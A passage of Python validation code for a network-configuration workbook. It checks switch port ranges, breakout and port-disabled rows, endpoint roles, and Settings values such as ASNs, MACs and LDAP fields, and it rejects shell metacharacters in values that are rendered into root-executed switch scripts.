            parent, subport = parsed
            if function == 'oob-switch':
                if role == 'oob_access':
                    valid = 1 <= parent <= 48 and subport is None
                    expected = 'SN2201 copper swp1-swp48 without subports'
                elif role == 'oob_uplink':
                    valid = 49 <= parent <= 52 and subport is None
                    expected = 'SN2201 uplink swp49-swp52'
                else:
                    continue
            else:
                valid = 1 <= parent <= 64 and (subport is None or 0 <= subport <= 7)
                expected = 'SN5600 fabric swp1-swp64 with subports s0-s7'

            if not valid:
                result.error(
                    'Switch hardware',
                    f"{result.at('Wire Map', row, port_col)}: {name} ({function}) uses {port_str} "
                    f"for profile '{profile}' role '{role}', but hardware allows "
                    f"{expected}."
                )


_PARSER_SPEED_RE = re.compile(r'^\d+(\.\d+)?[MGT]$')  # excel_parser's accepted Speed


def _whole_port_profiles(wb):
    """Port Profiles rows with Breakout == 1, as {name: (row, lanes, speed)},
    and the set of every declared Port Profiles name.

    Lanes/Speed are None when the cell is blank; non-numeric values are left
    to validate_port_profiles.
    """
    if 'VLANs & Profiles' not in wb.sheetnames:
        return {}, set()
    ws = wb['VLANs & Profiles']
    profiles, declared, col_map, in_section = {}, set(), None, False
    for row in range(1, ws.max_row + 1):
        val = _cell(ws, row, 1)
        if val == 'Port Profiles':
            in_section = True
            continue
        if not in_section:
            continue
        if not val or val == 'DHCP Relay':
            break
        if val == 'Profile':
            col_map = {str(ws.cell(row, c).value).strip().lower(): c
                       for c in range(1, ws.max_column + 1)
                       if ws.cell(row, c).value}
            continue
        if col_map is None:
            continue
        declared.add(str(val))
        values = {}
        for label in ('breakout', 'lanes'):
            v = _cell(ws, row, col_map.get(label))
            if isinstance(v, (int, float)) and float(v).is_integer():
                values[label] = int(v)
            elif isinstance(v, str) and v.isdigit():
                values[label] = int(v)
        if values.get('breakout') != 1:
            continue
        speed = _cell(ws, row, col_map.get('speed'))
        speed = str(speed).strip() if speed not in (None, '') else None
        if speed and not _PARSER_SPEED_RE.match(speed):
            speed = None  # the parser ignores it, so nothing is rendered
        profiles[str(val)] = (row, values.get('lanes'), speed)
    return profiles, declared


def _serving_switch_model(function, port):
    """Hardware model whose breakout table governs `port` on a `function` switch.

    None where no table applies: SN2201 copper ports have no breakout modes,
    and edge / air-oob devices are not rendered by this tool.
    """
    parsed = _parse_swp_port(port)
    if parsed is None or function not in _SWITCH_CATEGORIES \
            or function in ('edge', 'air-oob'):
        return None
    if function == 'oob-switch':
        return 'SN2201' if 49 <= parsed[0] <= 52 else None
    return 'SN5600'


_PD_UNMANAGED = ('edge', 'air-oob', 'ext-storage', 'external-conn',
                 'external-dhcp', 'utility', 'oob-server', 'dhcp')


def validate_port_disabled(wb, settings, nodes_function_map, result):
    """Wiremap `Port Disabled` column (ADR-0143).

    Reads every Wiremap row itself -- A-only and Z-only rows included -- so
    the spacer and no-peer skips of the other Wiremap checks do not apply.
    """
    import port_disabled as pd
    from utils import is_switch

    rows = pd.wiremap_entries(wb, every_row=True)

    def _cat(name):
        return _endpoint_category(name, None, nodes_function_map)

    def _switch(name, port):
        cat = _cat(name)
        if cat:
            return is_switch(cat) and cat not in _PD_UNMANAGED
        return str(port).lower().startswith('swp')

    # 8x breakout on an odd swpN consumes swpN+1. 8x is either the row's
    # Port Profile breakout or a sub-port s4-s7 in use.
    breakout = {}
    if 'VLANs & Profiles' in wb.sheetnames:
        ws = wb['VLANs & Profiles']
        hdr = next((r for r in range(1, min(ws.max_row, 60) + 1)
                    if str(ws.cell(r, 1).value or '').strip() == 'Profile'), None)
        if hdr:
            heads = {str(ws.cell(hdr, c).value or '').strip().lower(): c
                     for c in range(1, ws.max_column + 1)}
            bcol = heads.get('breakout')
            for r in range(hdr + 1, ws.max_row + 1):
                pname = ws.cell(r, 1).value
                if not pname:
                    break
                if bcol:
                    breakout[str(pname).strip().lower()] = str(ws.cell(r, bcol).value or '').strip()
    consumed = set()
    for row in rows:
        is_8x = breakout.get(str(row['profile']).strip().lower()) == '8'
        for _side, name, port in row['endpoints']:
            parsed = _parse_swp_port(port) if _switch(name, port) else None
            if parsed and parsed[0] % 2 and (
                    is_8x or (parsed[1] is not None and parsed[1] >= 4)):
                consumed.add((name, parsed[0] + 1))

    seen = {}
    for row in rows:
        r = row['row']
        where = f"Wiremap row {r}"
        if row['value'] is None:
            result.error('Wiremap', f"{where}: Port Disabled is '{row['raw']}'. "
                                    "Enter Yes or No (blank = No).")
            continue
        if pd.has_legacy_marker(row['profile']):
            result.warn('Wiremap', f"{where}: Network Profile '{row['profile']}' "
                           "disables the port the old way (ADR-0143). It still works in "
                           "nc-v9 and is rejected in nc-v10: set the profile the port is "
                           "for and Port Disabled = Yes.")
        if row['value'] and not row['endpoints']:
            result.error('Wiremap', f"{where}: Port Disabled is Yes but neither endpoint "
                                    "has a System Name and Port, so nothing would be "
                                    "disabled.")
            continue
        for _side, name, port in row['endpoints']:
            key = (name, port)
            if key in seen and seen[key][1] != row['value']:
                first_r, first_v = seen[key]
                yes_r, no_r = (first_r, r) if first_v else (r, first_r)
                result.error('Wiremap', f"{where}: {name} {port} has Port Disabled Yes "
                                        f"in row {yes_r} and No in row {no_r}. Use one "
                                        "value for the port.")
            seen.setdefault(key, (r, row['value']))
            if not row['value']:
                continue
            if _switch(name, port):
                parsed = _parse_swp_port(port)
                top = 52 if _cat(name) == 'oob-switch' else 64
                if parsed is None or not 1 <= parsed[0] <= top or (
                        parsed[1] is not None and parsed[1] > 7):
                    result.error('Wiremap', f"{where}: Port Disabled on {name} {port}: "
                                            f"{name} has no such port (swp1-swp{top}, "
                                            "sub-ports s0-s7).")
                elif (name, parsed[0]) in consumed:
                    result.error('Wiremap', f"{where}: {name} {port} is consumed by the "
                                            f"8x breakout on swp{parsed[0] - 1} and does "
                                            "not exist; it is already disabled. Remove "
                                            "Port Disabled or the row.")
                continue
            # Release owner, 2026-11-16: nc-v9 disables only switch ports; a
            # host or other non-switch endpoint keeps its configuration.
            peers = [(n, p) for _s, n, p in row['endpoints'] if _switch(n, p)]
            if peers:
                ends = ", ".join(f"{n} {p}" for n, p in peers)
                result.warn('Wiremap', f"{where}: {name} {port} stays configured: "
                                       f"Port Disabled shuts down only the switch port "
                                       f"({ends}). Connectivity returns if that switch "
                                       "port is re-enabled.")
            else:
                result.warn('Wiremap', f"{where}: {name} {port} gets no generated "
                                          "config, so Port Disabled cannot disable it. "
                                          "Disable it on the device itself.")

    # Deployment.disabled_ports: deprecated, keeps its nc-v9 effect.
    raw = str((settings or {}).get('disabled_ports') or '').strip()
    if not raw:
        return
    # TODO(nc-v10, ADR-0143 D7): make a set value an error with this guidance.
    result.warn('Settings', "disabled_ports is deprecated (ADR-0143). A set value is "
                               "rejected in nc-v10. It sets interfaces_disabled in "
                               "group_vars core.yml, csl.yml and cl.yml, and in the "
                               "host_vars of a core/csl/cl switch only when the Wiremap "
                               "gives it no direct interfaces; every other switch's "
                               "host_vars override it. Set Port Disabled = Yes on the "
                               "Wiremap rows instead.")
    # E6 includes Yes rows: they keep their profile config, which names the
    # port that the field's `link breakout disabled` removes.
    ports = {int(p) for p in re.findall(r'\d+', raw)}
    for row in rows:
        for _side, name, port in row['endpoints']:
            parsed = _parse_swp_port(port)
            if parsed and parsed[0] in ports and _cat(name) in _CONVERGED_LEAF_CATEGORIES:
                result.error('Settings', f"disabled_ports lists port {parsed[0]}, but "
                                         f"Wiremap row {row['row']} cables {name} {port}. "
                                         "Remove the port from disabled_ports. To keep "
                                         "the port down, set Port Disabled = Yes on the "
                                         "Wiremap row instead.")


def validate_whole_port_profile_modes(wb, nodes_function_map, result):
    """A Breakout == 1 profile must match a supported whole-port profile.

    _WHOLE_PORT_MODES lists the (Lanes, Speed) pairs per serving model; the
    error lists them (WHOLE_PORT_SUPPORTED_LINE) and nothing else. Blank
    Lanes/Speed are not compared, nor is a Speed the parser ignores (e.g.
    lowercase '800g'). Per-rail GPU references are checked as the GPU profile
    (_effective_port_profile), as the parser renders them.

    A Breakout 1 GPU profile is refused whatever its Lanes/Speed
    (GPU_WHOLE_PORT_UNSUPPORTED_LINE): no architecture's GPU NIC uses a
    whole port, and the per-switch GPU rails do not render one.
    """
    profiles, declared = _whole_port_profiles(wb)
    if not profiles or 'Wire Map' not in wb.sheetnames:
        return
    ws = wb['Wire Map']
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind='wiremap')
    except ValueError:
        return
    ends = (('system_name', 'system_role', 'nic_port'),
            ('switch_name', 'switch_role', 'switch_port'))
    if col_map.get('network_profile') is None or any(
            col_map.get(n) is None or col_map.get(p) is None for n, _r, p in ends):
        return

    hits = {}  # (profile, model) -> [first cell ref, port count]
    for row in range(2, ws.max_row + 1):
        profile = _effective_port_profile(
            _cell(ws, row, col_map['network_profile']), declared)
        if profile not in profiles:
            continue
        for name_key, role_key, port_key in ends:
            name = _cell(ws, row, col_map[name_key])
            port = _cell(ws, row, col_map[port_key])
            function = _endpoint_category(name, _cell(ws, row, col_map.get(role_key)),
                                          nodes_function_map)
            model = _serving_switch_model(function, port)
            if model is None:
                continue
            hit = hits.setdefault((profile, model),
                                  [f"{result.at('Wire Map', row, col_map[port_key])} "
                                   f"({name} {port})", 0])
            hit[1] += 1

    for (profile, model), (first, count) in hits.items():
        prof_row, lanes, speed = profiles[profile]
        if profile == _GPU_PROFILE_NAME:
            result.error("VLANs & Profiles",
                         f"Port Profiles row {prof_row} ('{profile}'): Breakout 1 "
                         f"profile cabled to {model} ({count} port(s) of this "
                         f"profile, first: {first}).\n  "
                         f"{GPU_WHOLE_PORT_UNSUPPORTED_LINE}")
            continue
        rows = _WHOLE_PORT_MODES[model]
        if any((lanes is None or lanes == r_lanes) and (speed is None or speed == r_speed)
               for r_lanes, r_speed in rows):
            continue
        result.error("VLANs & Profiles",
                     f"Port Profiles row {prof_row} ('{profile}'): Breakout 1 "
                     f"profile cabled to {model} ({count} port(s) of this "
                     f"profile, first: {first}).\n  {WHOLE_PORT_SUPPORTED_LINE}")


_HOST_PROFILE_KINDS = ('cpu', 'gpu', 'support', 'storage')


def validate_wiremap_endpoint_roles(wb, result, sheet_name="Wiremap"):
    """Reject Wiremap links whose endpoints cannot be told apart (ERA-209, ADR-0148).

    Endpoints are identified by Switch Data `Name` / Host Data `System Name`
    membership, so a host-to-switch link may be authored with either one on
    side A. Rejected: both endpoints hosts; both switches on a host profile;
    a switch-style (`swpN`) port on the host endpoint.
    """
    from intake_to_legacy import _endpoint_names
    from utils import SWP_HOST_PORT_RE
    from intake_reader import column_map as intake_column_map, header_row as intake_header_row
    if sheet_name not in wb.sheetnames:
        return
    ws = wb[sheet_name]
    switches, hosts = _endpoint_names(wb)
    cols = intake_column_map(ws)
    keys = ('system name (a)', 'port (a)', 'system name (z)', 'port (z)', 'network profile')
    if any(k not in cols for k in keys):
        return
    for row in range(intake_header_row(ws) + 1, ws.max_row + 1):
        a, pa, z, pz, prof = (str(ws.cell(row, cols[k]).value or '').strip() for k in keys)
        if not a or not z or is_bside_sentinel(z):
            continue
        if a in hosts and z in hosts:
            result.error(sheet_name,
                         f"Row {row}: both endpoints are hosts in Host Data ({a}, {z}). "
                         f"A Wiremap link joins a host to a switch, or two switches. "
                         f"Fix the System Name on one side.")
        elif (a in switches and z in switches
              and classify_net_profile(prof) in _HOST_PROFILE_KINDS):
            result.error(sheet_name,
                         f"Row {row}: profile '{prof}' connects a host, but both endpoints "
                         f"are switches in Switch Data ({a}, {z}). Fix the System Name "
                         f"or the Network Profile.")
        for host, port, peer in ((a, pa, z), (z, pz, a)):
            if (host in hosts and peer in switches and SWP_HOST_PORT_RE.match(port)
                    and classify_net_profile(prof) in _HOST_PROFILE_KINDS):
                result.error(sheet_name,
                             f"Row {row}: host {host}'s port is '{port}', a switch-style "
                             f"name. Give the host's NIC label or ethN.")
        if (a not in switches and a not in hosts and z in switches
                and not is_bside_sentinel(a)):
            result.warn(sheet_name,
                        f"Row {row}: System Name (A) '{a}' is not listed in the Switch "
                        f"Data / Host Data. Switch configs will still cable the port to "
                        f"this name.")


def _is_valid_ip(ip_str):
    """Check if string is a valid IPv4 address."""
    try:
        ipaddress.IPv4Address(ip_str)
        return True
    except (ValueError, ipaddress.AddressValueError):
        return False


def _is_valid_cidr(cidr_str):
    """Check if string is a valid IPv4 network in CIDR notation."""
    try:
        ipaddress.IPv4Network(cidr_str, strict=False)
        return True
    except (ValueError, ipaddress.AddressValueError):
        return False


# ---------------------------------------------------------------------------
# Sheet-level validators
# ---------------------------------------------------------------------------

def validate_sheets(wb, result):
    """Check that all required sheets exist."""
    # These are the legacy-shaped sheet names. An intake workbook reaches
    # here with the legacy views already built over it, so a genuine miss
    # means the adapter could not derive that sheet.
    for sheet in REQUIRED_SHEETS:
        if sheet not in wb.sheetnames:
            result.error("Workbook", f"Missing required sheet: '{sheet}'")

    if 'Wire Map' not in wb.sheetnames:
        result.warn("Workbook", "Missing 'Wire Map' sheet — topology and port config will not be generated.")

    if 'Air_Only' not in wb.sheetnames:
        result.warn("Workbook", "Missing 'Air_Only' sheet — Air virtual nodes will not be detected.")


def validate_settings(ws, result):
    """Validate Settings sheet keys and value formats."""
    settings = {}
    # S3: detect duplicate Settings keys — parser silently last-wins.
    seen_keys = {}
    # R4-06: track whether we're inside the VERSIONS sub-section. Those
    # rows pair `switch_function` → `cumulus_version` and are parsed
    # separately by parse_versions(); they aren't Settings keys.
    in_versions = False
    for row in range(1, ws.max_row + 1):
        key = _cell(ws, row, 1)
        val = _cell(ws, row, 2)
        if key is None:
            in_versions = False  # blank row closes the section
            continue
        key_lower = str(key).strip().lower().replace(' ', '_').replace('-', '_')
        # Section-header tracking: 'versions' opens the sub-section; any
        # other ALL-CAPS-section header closes it.
        if key_lower == 'versions':
            in_versions = True
            continue
        if key_lower in ('general', 'air_deployment', 'network', 'management',
                          'telemetry', 'advanced'):
            in_versions = False
            continue
        # Column headers
        if key_lower in ('setting', 'value', 'switch_function'):
            continue
        if in_versions:
            continue  # skip rows inside the VERSIONS table
        if key_lower in seen_keys:
            result.error("Settings",
                         f"Row {row}: duplicate key '{key_lower}' (also on row "
                         f"{seen_keys[key_lower]}). Parser silently uses the "
                         f"last value; one of the two is ignored.")
        seen_keys[key_lower] = row
        settings[key_lower] = val

    # Required keys
    for k in REQUIRED_SETTINGS_KEYS:
        if k not in settings or settings[k] is None or str(settings[k]).strip() == '':
            result.error("Settings", f"Missing required key: '{k}'")

    # Architecture
    arch = str(settings.get('architecture', '')).strip()
    if arch and arch not in VALID_ARCHS:
        result.error("Settings", f"Invalid architecture: '{arch}' (valid: {', '.join(VALID_ARCHS)})")

    # mgmt_subnets: retired. It remains an OPTIONAL settings key
    # (see OPTIONAL_SETTINGS_KEYS) purely so its presence triggers this
    # specific migration error rather than a generic "unknown key" warning.
    if settings.get('mgmt_subnets') not in (None, ''):
        result.error("Settings",
                     "mgmt_subnets is no longer supported. Declare the "
                     "OOB subnet on the OOB VLAN row in 'VLANs & Profiles' (VRF "
                     "OOB) and set each OOB switch's 'OOB VLAN' column on the Nodes "
                     "tab.")

    # S9: air_mgmt_subnet must not overlap the OOB VLAN subnet(s). NOTE:
    # air_mgmt_subnet is authored on the Air_Only sheet, not Settings, so this
    # overlap check runs in validate_excel() (via _validate_air_mgmt_overlap)
    # once the Air_Only value and the Nodes/VLANs sheets have been resolved —
    # not here, where settings has no air_mgmt_subnet yet.

    # management_switches — retired. The OOB switch
    # count is derived from the Active oob-switch rows on the Nodes tab, not
    # from a Settings integer. A stale present value is ignored (not an
    # error) — just a soft WARN so authors know it no longer does anything.
    if settings.get('management_switches') not in (None, ''):
        result.warn("Settings",
                     "management_switches is ignored — the OOB switch count "
                     "is derived from the oob-switch rows on the Nodes tab.")

    # bgp_asn — must be a valid ASN: positive integer, ≤ 2^32-1 (4-byte
    # max), not the reserved 0 or 23456. Reject floats outright (silent
    # truncation), reject >2^32-1 (overflow).
    asn = settings.get('bgp_asn')
    if asn is not None:
        if isinstance(asn, float) and not asn.is_integer():
            result.error("Settings",
                         f"bgp_asn must be an integer, got float {asn} "
                         f"(silent truncation hides the typo).")
        else:
            try:
                asn_int = int(asn)
                if asn_int < 1:
                    result.error("Settings", f"bgp_asn must be positive, got {asn_int}")
                elif asn_int > 0xFFFFFFFF:
                    result.error("Settings",
                                 f"bgp_asn = {asn_int} exceeds 2^32-1 "
                                 f"({0xFFFFFFFF}); 4-byte ASN max is exceeded.")
                elif asn_int == 23456:
                    result.error("Settings",
                                 "bgp_asn = 23456 is reserved by RFC 4893 for "
                                 "4-byte ASN transition. Choose another.")
            except (TypeError, ValueError):
                result.error("Settings", f"bgp_asn must be an integer, got '{asn}'")

    # loopback_base — first 3 octets of IP
    lb = settings.get('loopback_base')
    if lb:
        lb_str = str(lb).strip()
        if not _is_valid_ip(f"{lb_str}.1"):
            result.error("Settings", f"Invalid loopback_base: '{lb_str}' (expected first 3 octets, e.g. '172.16.176')")

    # disabled_ports — CSV of integers in 1-64 range (no Cumulus model in
    # this lineup has > 64 base ports; port 0 doesn't exist).
    dp = settings.get('disabled_ports')
    if dp:
        for part in str(dp).split(','):
            part = part.strip()
            if part:
                try:
                    p = int(part)
                    if p < 1 or p > 64:
                        result.error("Settings",
                                     f"disabled_ports entry {p} out of range "
                                     f"(must be 1-64; port 0 doesn't exist, ports "
                                     f"> 64 aren't on any Cumulus model in this lineup).")
                except ValueError:
                    result.error("Settings", f"Invalid port number in disabled_ports: '{part}'")

    # ztp_server — valid IP
    ztp = settings.get('ztp_server')
    if ztp and str(ztp).strip():
        if not _is_valid_ip(str(ztp).strip()):
            result.error("Settings", f"Invalid ztp_server IP: '{ztp}'")

    # MAC addresses — format check + reject broadcast/multicast/all-zero
    # (these would brick EVPN MH at apply time).
    mac_values = {}
    for key in ('mh_mac', 'anycast_mac'):
        mac = settings.get(key)
        if mac and str(mac).strip():
            mac_str = str(mac).strip()
            if not MAC_RE.match(mac_str):
                result.error("Settings", f"Invalid MAC format for {key}: '{mac}'")
                continue
            mac_values[key] = mac_str
            # Normalize for value checks
            mac_hex = mac_str.replace(':', '').replace('-', '').lower()
            if mac_hex == '0' * 12:
                result.error("Settings",
                             f"{key} is all-zero ({mac_str}) — invalid MAC; "
                             f"will brick EVPN MH config.")
            elif mac_hex == 'f' * 12:
                result.error("Settings",
                             f"{key} is broadcast (ff:ff:ff:ff:ff:ff) — invalid "
                             f"MAC; will brick EVPN MH config.")
            elif int(mac_hex[1], 16) & 1:  # multicast bit in first octet
                result.error("Settings",
                             f"{key} '{mac_str}' is a multicast MAC (first "
                             f"octet's LSB is 1). EVPN MH requires a unicast MAC.")

    # ldap_servers — CSV of IPs
    ldap_servers = settings.get('ldap_servers')
    if ldap_servers and str(ldap_servers).strip():
        for part in str(ldap_servers).split(','):
            part = part.strip()
            if part and not _is_valid_ip(part):
                result.error("Settings", f"Invalid IP in ldap_servers: '{part}'")

    # R3-5: if ldap_enabled, require populated ldap fields. Operators
    # have shipped configs with ldap_enabled=Yes but blank ldap_servers /
    # base_dn / root_dn — the switch template emits MISSING_X_SET_IN_EXCEL
    # literals for servers/base_dn, and the LDAP server role needs root_dn.
    ldap_enabled = str(settings.get('ldap_enabled', '') or '').strip().lower()
    if ldap_enabled in ('yes', 'true', '1'):
        for required in ('ldap_servers', 'ldap_base_dn', 'ldap_root_dn'):
            val = settings.get(required)
            if val is None or not str(val).strip():
                result.error("Settings",
                             f"ldap_enabled=Yes but '{required}' is empty. "
                             f"LDAP config will ship to switches with broken/"
                             f"placeholder values. Either fill in '{required}' "
                             f"or set ldap_enabled=No.")

    # R3-4: mh_mac and anycast_mac must not collide. The same MAC value
    # used as EVPN ES segment system MAC AND gateway anycast MAC creates
    # ambiguity in the EVPN control plane.
    if (mac_values.get('mh_mac') and mac_values.get('anycast_mac')
            and mac_values['mh_mac'].lower() == mac_values['anycast_mac'].lower()):
        result.error("Settings",
                     f"mh_mac and anycast_mac are both set to "
                     f"'{mac_values['mh_mac']}'. These must be distinct: "
                     f"mh_mac is the EVPN MH system-id MAC, anycast_mac is "
                     f"the gateway VRR MAC. Same value collides at apply time.")

    # exit_dhcp_servers — CSV of IPs
    exit_dhcp = settings.get('exit_dhcp_servers')
    if exit_dhcp and str(exit_dhcp).strip():
        for part in str(exit_dhcp).split(','):
            part = part.strip()
            if part and not _is_valid_ip(part):
                result.error("Settings", f"Invalid IP in exit_dhcp_servers: '{part}'")

    # gpu_vlan_mode — allowed values
    valid_gpu_modes = {'single', 'per_rail', 'per_rail_per_plane'}
    gpu_mode = settings.get('gpu_vlan_mode')
    if gpu_mode is not None and str(gpu_mode).strip():
        mode_val = str(gpu_mode).strip().lower()
        if mode_val not in valid_gpu_modes:
            result.error("Settings",
                         f"Invalid gpu_vlan_mode: '{gpu_mode}'. "
                         f"Allowed: {', '.join(sorted(valid_gpu_modes))}.")

    # Deprecated: vlan_per_gpu was renamed to gpu_vlan_mode. Hard-fail with
    # a clear migration message so operators copying from stale templates
    # don't get silent no-ops.
    if 'vlan_per_gpu' in settings:
        result.error("Settings",
                     "Setting 'vlan_per_gpu' was renamed to 'gpu_vlan_mode'. "
                     "Replace the row name and change the value: "
                     "'No' -> 'single', 'Yes' -> 'per_rail'. "
                     "New value 'per_rail_per_plane' is also available.")

    # oob_uplink_mode — allowed values
    valid_oob_modes = {'l2', 'l3'}
    oob_mode = settings.get('oob_uplink_mode')
    if oob_mode is not None and str(oob_mode).strip():
        mode_val = str(oob_mode).strip().lower()
        if mode_val not in valid_oob_modes:
            result.error("Settings",
                         f"Invalid oob_uplink_mode: '{oob_mode}'. "
                         f"Allowed (case-insensitive): {', '.join(sorted(valid_oob_modes))}.")


    # R4-09: boolean Settings keys should be Yes/No (or yes/no, true/false).
    # Python True/False booleans typed into the cell are inconsistent —
    # some keys honor them, others silently drop. Warn so operators
    # standardize on Yes/No strings.
    _BOOL_KEYS = ('deploy_in_air', 'ldap_enabled', 'ztp_enabled',
                   'status_page_enabled', 'telemetry_enabled',
                   'storage_multihoming_enabled')
    _BOOL_OK = {'yes', 'no', 'true', 'false', '1', '0'}
    for k in _BOOL_KEYS:
        v = settings.get(k)
        if v is None or v == '':
            continue
        if isinstance(v, bool):
            result.warn("Settings",
                        f"'{k}' is a native Python boolean ({v}); the parser "
                        f"handles some boolean keys differently when typed as "
                        f"True/False vs 'Yes'/'No'. Use 'Yes' or 'No' for "
                        f"consistency.")
            continue
        if k == 'storage_multihoming_enabled' and isinstance(v, (int, float)):
            # ADR-0125: a numeric cell reads like its text, 0/0.0 No, 1/1.0 Yes.
            if v not in (0, 1):
                result.error("Settings",
                             f"'{k}' must be Yes/No (or a number 0/1), "
                             f"got {v!r}.")
            continue
        if str(v).strip().lower() not in _BOOL_OK:
            result.error("Settings",
                         f"'{k}' must be Yes/No (or yes/no/true/false), "
                         f"got {v!r}.")

    # R4-07: type strictness on integer-valued Settings keys. Without this,
    # `tiers='1'` (text-formatted cell) propagates as a string into
    # group_vars/all/main.yml; downstream Jinja `{% if tiers > 1 %}`
    # compares string-vs-int and is silently wrong.
    inference_arch = str(settings.get("architecture") or "").strip().endswith("-NA")
    for k in ('tiers', 'ns_tiers', 'ew_tiers',
              'num_physical_ports', 'gpu_planes'):
        v = settings.get(k)
        if v is None or v == '':
            continue
        minimum = 0 if k == "ew_tiers" and inference_arch else 1
        requirement = "non-negative" if minimum == 0 else "positive"
        # bool is a subclass of int — exclude.
        if isinstance(v, bool):
            result.error("Settings",
                         f"'{k}' must be a {requirement} integer, got {v!r} "
                         f"(Yes/No is for boolean keys; this key takes a number).")
            continue
        if isinstance(v, int):
            if v < minimum:
                result.error("Settings", f"'{k}' must be {requirement}, got {v}.")
            continue
        # float ok if it's whole-number-valued
        if isinstance(v, float):
            if v < minimum or v != int(v):
                result.error("Settings",
                             f"'{k}' must be a {requirement} integer, got {v} "
                             f"(non-integer float).")
            continue
        # str — operator typed text into a numeric cell
        try:
            iv = int(str(v).strip())
            if iv < minimum:
                result.error("Settings", f"'{k}' must be {requirement}, got {iv}.")
            else:
                result.warn("Settings",
                            f"'{k}' is text-formatted ('{v}'); change the cell "
                            f"format to Number so downstream Jinja comparisons "
                            f"don't silently compare string-vs-int.")
        except (TypeError, ValueError):
            result.error("Settings",
                         f"'{k}' must be a {requirement} integer, got {v!r}.")

    # R4-06: warn on documented-but-not-implemented Settings keys.
    for dead_key, why in DEAD_SETTINGS_KEYS.items():
        if dead_key in settings and settings[dead_key] not in (None, ''):
            result.warn("Settings",
                        f"'{dead_key}' is set but has no effect — {why}. "
                        f"Remove the row to silence this warning.")

    # Pre/post-login messages — soft sanity check for control characters
    # other than newline + tab. NVUE accepts most printable text including
    # Unicode, but raw control chars (e.g. \r, \x07, \x1b) break the
    # rendered .sh shell quoting or display oddly on the switch. Warn
    # rather than error — operator may have legitimate exotic content.
    for banner_key in ("pre_login_message", "post_login_message"):
        val = settings.get(banner_key)
        if not val:
            continue
        bad = [c for c in str(val)
               if ord(c) < 32 and c not in ('\n', '\t')]
        if bad:
            result.warn(
                "Settings",
                f"'{banner_key}' contains {len(bad)} ASCII control "
                f"character(s) other than newline/tab — these may render "
                f"oddly in the NVUE banner or break shell quoting. "
                f"Strip them if the banner displays wrong on the switch."
            )

    # R4-08: scan for formula cells that evaluated to None under
    # data_only=True (formula cell with no cached value — happens when an
    # openpyxl-written workbook is loaded before Excel/LibreOffice has
    # computed the cell). Operator's intent silently vanishes.
    for row in range(1, ws.max_row + 1):
        for col in (1, 2):
            cell = ws.cell(row=row, column=col)
            if cell.data_type == 'f' and cell.value in (None, ''):
                result.warn("Settings",
                            f"Row {row} col {col}: cell contains a formula "
                            f"('{cell.value}') with no cached value. Open the "
                            f"workbook in Excel/LibreOffice, recompute, save, "
                            f"and re-run — or replace with a literal.")

    # R4-06 / R4-19 / R3-9: warn on Settings keys that don't appear in
    # REQUIRED + OPTIONAL + DEAD lists. Catches typos like `nodes_per_us`.
    all_known_keys = (set(REQUIRED_SETTINGS_KEYS)
                       | set(OPTIONAL_SETTINGS_KEYS)
                       | set(DEAD_SETTINGS_KEYS.keys())
                       | {'architecture', 'vlan_per_gpu'})  # vlan_per_gpu already errored above
    for k in sorted(settings.keys()):
        if k not in all_known_keys:
            result.warn("Settings",
                        f"Unknown key '{k}' — typo, or no consumer in the "
                        f"current pipeline. Documented keys: "
                        f"{', '.join(sorted(REQUIRED_SETTINGS_KEYS + OPTIONAL_SETTINGS_KEYS))}.")

    # SEC (scan finding #1): reject shell-injection vectors in Settings scalars
    # that render unquoted into root-executed config scripts. These structured
    # fields (hostnames, IPs, LDAP DNs, timezone) have no legitimate need for
    # shell metacharacters or control characters.
    # Newlines and commas are legitimate value separators for the multi-value
    # fields here (ntp_servers is one host per line; ldap_servers is CSV;
    # LDAP DNs use commas between RDNs), so we validate each token individually
    # rather than flagging the separator itself.
    for key in SHELL_INJECTION_PRONE_KEYS:
        val = settings.get(key)
        if val in (None, ''):
            continue
        for token in re.split(r'[\n,]', str(val)):
            token = token.strip()
            if not token:
                continue
            if len(token) > _MAX_SETTINGS_SCALAR_LEN:
                result.error("Settings",
                             f"'{key}' has a {len(token)}-character entry — exceeds "
                             f"the {_MAX_SETTINGS_SCALAR_LEN}-char limit. This value is "
                             f"rendered into a root-executed switch config; "
                             f"suspiciously long values are rejected.")
            m = _SHELL_META_RE.search(token)
            if m:
                result.error("Settings",
                             f"'{key}' entry {token!r} contains the disallowed "
                             f"character {m.group()!r}. This value is rendered "
                             f"unquoted into a root-executed config script, so shell "
                             f"metacharacters and control characters are rejected to "
                             f"prevent command injection.")

    return settings


_ENABLED_VALUES = frozenset({'yes', 'no', 'true', 'false', '1', '0', '', 'air'})


def validate_nodes(ws, result, settings=None):
    """Validate Nodes sheet: required columns, IP formats, duplicates.

    Returns a list of dicts with parsed node data for cross-validation:
        [{'function': str, 'ip': str, 'prefix': int, 'gateway': str, 'row': int}, ...]
    """
    # Verify headers — required columns must be PRESENT, no silent fallback
    # to hardcoded column indices. Operators have deleted required columns
    # before; the fallback hid the mistake.
    headers = [_cell(ws, 1, c) for c in range(1, ws.max_column + 1)]
    required_headers = ['Function', 'Mgmt IP Address']
    missing_required = [h for h in required_headers if h not in headers]
    for h in missing_required:
        result.error("Nodes", f"Missing required column header: '{h}'")
    if missing_required:
        # Without the required headers we can't validate further — bail early
        return []

    # Find column indices from headers
    col_map = {}
    for c in range(1, ws.max_column + 1):
        h = _cell(ws, 1, c)
        if h:
            col_map[h] = c

    func_col = col_map.get('Function', NODE_COL_FUNCTION)
    name_col = col_map.get('Name', NODE_COL_NAME)
    mac_col = col_map.get('MAC Address for ZTP', NODE_COL_MAC)
    ip_col = col_map.get('Mgmt IP Address', NODE_COL_MGMT_IP)
    prefix_col = col_map.get('Prefix', NODE_COL_PREFIX)
    gateway_col = col_map.get('Gateway', NODE_COL_GATEWAY)
    oob_vlan_col = col_map.get('OOB VLAN')  # optional; not all sheets have it
    oob_svi_col = col_map.get('OOB in')  # intake-only explicit OOB SVI
    enabled_col = col_map.get('Enabled')  # optional, not all sheets have it
    type_col = col_map.get('Type')        # optional, new in 2026-05-28
    # Notes column ('Notes') is purely informational, no validator rules.

    functions_seen = []
    names_seen = []
    ips_seen = []
    parsed_nodes = []
    node_count = 0
    has_core = False
    arch = (settings or {}).get('architecture', '')
    enforcement = ROLE_ENFORCEMENT.get(arch, 'warn')
    non_canonical_funcs = []  # rolled up at end into one warn/error

    # When deploying in Air, switches get auto-assigned mgmt IPs — don't require them
    deploy_in_air = False
    if settings:
        deploy_in_air = str(settings.get('deploy_in_air', '')).strip().lower() in ('yes', 'true', '1')

    for row in range(2, ws.max_row + 1):
        func = _cell(ws, row, func_col)
        if func is None or str(func).strip() == '':
            continue

